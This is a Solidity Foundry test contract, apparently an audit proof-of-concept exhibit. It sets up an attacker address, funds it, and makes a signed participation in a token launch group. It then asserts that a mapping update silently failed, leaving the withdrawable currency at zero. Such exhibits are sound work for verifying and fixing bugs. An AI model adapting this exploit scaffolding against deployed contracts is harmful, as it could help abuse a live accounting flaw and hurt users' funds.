// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L11_r1 is ExhibitHarness {
    bytes32 constant GROUP_ID = "gasgroup1";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupFinalizesGroup();
        _fundAttacker(attacker);
        _participate(attacker);

        // Claimed harm: the mapping set silently failed, leaving withdrawable at 0
        // while the participation was recorded. On correct code this is non-zero.
        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertEq(withdrawable, 0, "set did not silently fail");
    }

    function _setupFinalizesGroup() private {
        CurrencyConfig memory currencyConfig =
            CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP_ID, address(currency), currencyConfig, settings);
    }

    function _fundAttacker(address attacker) private {
        vm.prank(admin.addr);
        currency.transfer(attacker, 2000 * 10 ** launch.tokenDecimals());
    }

    function _participate(address attacker) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GROUP_ID,
            launchParticipationId: "part1",
            userId: "user1",
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** launch.tokenDecimals(),
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        currency.approve(address(launch), 1000 * 10 ** launch.tokenDecimals());
        launch.participate(req, sig);
        vm.stopPrank();
    }
}
